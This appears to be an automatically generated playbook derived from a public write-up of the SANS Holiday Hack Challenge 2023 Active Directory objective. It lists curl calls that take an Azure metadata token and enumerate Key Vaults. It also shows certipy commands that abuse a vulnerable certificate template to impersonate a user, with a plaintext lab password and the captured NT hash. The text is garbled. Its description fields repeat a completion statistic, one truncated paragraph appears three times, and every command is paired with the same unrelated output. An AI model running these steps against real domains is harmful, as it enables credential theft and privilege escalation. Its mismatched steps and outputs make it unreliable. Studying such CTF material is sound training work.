# OBJECTIVE 19 - Active Directory

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-A44C1970EE7E3A1C`
> Repository: beta-j/SANS-Holiday-Hack-Challenge-2023
> Original path: OBJECTIVE 19 - Active Directory .md
> Source: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2023/blob/ca1bcfe001b310f6186a0b959ae05824e829dd6e/OBJECTIVE%2019%20-%20Active%20Directory%20.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** SANS Holiday Hack Challenge 2023
**Difficulty:** 

## Description

_Completed by 3.03% of challenge participants_

## Concept

_Completed by 3.03% of challenge participants_

## Objective

_Completed by 3.03% of challenge participants_

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- PROCEDURE :
- PROCEDURE : (command 2)
- PROCEDURE : (command 3)

## Tools

curl, file, smbclient, impacket

## Phases

### analysis: PROCEDURE :

Now that we are logged in as alabaster (after complecting OBJECTIVE 17 - Certificate SSHennanigans), we can go ahead and request an Azure access token for our new user: Now we can list the available resources on Azure by calling the REST API with curl: We’ll assing this new token to the shell variable $TOKEN2 and we can now find more information about the key vaults. We can get a list of secrets by using the following API call, from which we learn that there is a secret called tmpAddUserScript w

```bash
curl 'http://{target_ip}/metadata/identity/oauth2/token?api-version=2021-02-01&resource=https://management.azure.com/' -H Metadata:true -s | jq
```

**Expected:** $ certipy find -vulnerable -dc-ip {target_ip} -target northpole.local -u elfy@northpole.local -p "J4\`ufC49/J4766"
...
$ GetADUsers.py -all northpole.local/elfy:J4\`ufC49/J4766 -dc-ip {target_ip}
...
$ certipy req -u elfy@northpole.local -p "J4\`ufC49/J4766" -ca northpole-npdc01-CA -template NorthPoleUsers -upn wombleycube@northpole.local -dc-ip {target_ip}
...
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 77
[*] Got certificate with UPN 'wombleycube@northpole.local'
[*] Certificate has no object SID
[*] Saved certificate and private key to 'wombleycube.pfx'
...
$ certipy auth -pfx wombleycube.pfx -dc-ip {target_ip}
...
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: wombleycube@northpole.local
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'wombleycube.ccache'
[*] Trying to retrieve NT hash for 'wombleycube'
[*] Got hash for 'wombleycube@northpole.local': aad3b435b51404eeaad3b435b51404ee:5740373231597863662f6d50484d3e23

### analysis: PROCEDURE : (command 2)

Now that we are logged in as alabaster (after complecting OBJECTIVE 17 - Certificate SSHennanigans), we can go ahead and request an Azure access token for our new user: Now we can list the available resources on Azure by calling the REST API with curl: We’ll assing this new token to the shell variable $TOKEN2 and we can now find more information about the key vaults. We can get a list of secrets by using the following API call, from which we learn that there is a secret called tmpAddUserScript w

```bash
curl https://management.azure.com/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resources?api-version=2021-04-01 -H "Authorization: Bearer $TOKEN"
```

**Expected:** $ certipy find -vulnerable -dc-ip {target_ip} -target northpole.local -u elfy@northpole.local -p "J4\`ufC49/J4766"
...
$ GetADUsers.py -all northpole.local/elfy:J4\`ufC49/J4766 -dc-ip {target_ip}
...
$ certipy req -u elfy@northpole.local -p "J4\`ufC49/J4766" -ca northpole-npdc01-CA -template NorthPoleUsers -upn wombleycube@northpole.local -dc-ip {target_ip}
...
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 77
[*] Got certificate with UPN 'wombleycube@northpole.local'
[*] Certificate has no object SID
[*] Saved certificate and private key to 'wombleycube.pfx'
...
$ certipy auth -pfx wombleycube.pfx -dc-ip {target_ip}
...
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: wombleycube@northpole.local
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'wombleycube.ccache'
[*] Trying to retrieve NT hash for 'wombleycube'
[*] Got hash for 'wombleycube@northpole.local': aad3b435b51404eeaad3b435b51404ee:5740373231597863662f6d50484d3e23

### analysis: PROCEDURE : (command 3)

Now that we are logged in as alabaster (after complecting OBJECTIVE 17 - Certificate SSHennanigans), we can go ahead and request an Azure access token for our new user: Now we can list the available resources on Azure by calling the REST API with curl: We’ll assing this new token to the shell variable $TOKEN2 and we can now find more information about the key vaults. We can get a list of secrets by using the following API call, from which we learn that there is a secret called tmpAddUserScript w

Documented artifact:
{  "value": [
    {
      "id": "/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourceGroups/northpole-rg1/providers/Microsoft.KeyVault/vaults/northpole-it-kv",
      "name": "northpole-it-kv",
      "type": "Microsoft.KeyVault/vaults",
      "location": "eastus",
      "tags": {}
    },
    {
      "id": "/subscriptions/2b0942f3-9bca-484b-a508-abdae2db5e64/resourceGroups/northpole-rg1/providers/Microsoft.KeyVault/vaults/northpole-ssh-certs-kv",
      "name": "northpole-ssh-certs-kv",
      "type": "Microsoft.KeyVault/vaults",
      "location": "eastus",
      "tags": {}
    }]}

**Expected:** $ certipy find -vulnerable -dc-ip {target_ip} -target northpole.local -u elfy@northpole.local -p "J4\`ufC49/J4766"
...
$ GetADUsers.py -all northpole.local/elfy:J4\`ufC49/J4766 -dc-ip {target_ip}
...
$ certipy req -u elfy@northpole.local -p "J4\`ufC49/J4766" -ca northpole-npdc01-CA -template NorthPoleUsers -upn wombleycube@northpole.local -dc-ip {target_ip}
...
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Requesting certificate via RPC
[*] Successfully requested certificate
[*] Request ID is 77
[*] Got certificate with UPN 'wombleycube@northpole.local'
[*] Certificate has no object SID
[*] Saved certificate and private key to 'wombleycube.pfx'
...
$ certipy auth -pfx wombleycube.pfx -dc-ip {target_ip}
...
Certipy v4.8.2 - by Oliver Lyak (ly4k)

[*] Using principal: wombleycube@northpole.local
[*] Trying to get TGT...
[*] Got TGT
[*] Saved credential cache to 'wombleycube.ccache'
[*] Trying to retrieve NT hash for 'wombleycube'
[*] Got hash for 'wombleycube@northpole.local': aad3b435b51404eeaad3b435b51404ee:5740373231597863662f6d50484d3e23

## Source

- Repository: `beta-j/SANS-Holiday-Hack-Challenge-2023`
- Path: `OBJECTIVE 19 - Active Directory .md`
- Commit: `ca1bcfe001b310f6186a0b959ae05824e829dd6e`
- URL: https://github.com/beta-j/SANS-Holiday-Hack-Challenge-2023/blob/ca1bcfe001b310f6186a0b959ae05824e829dd6e/OBJECTIVE%2019%20-%20Active%20Directory%20.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
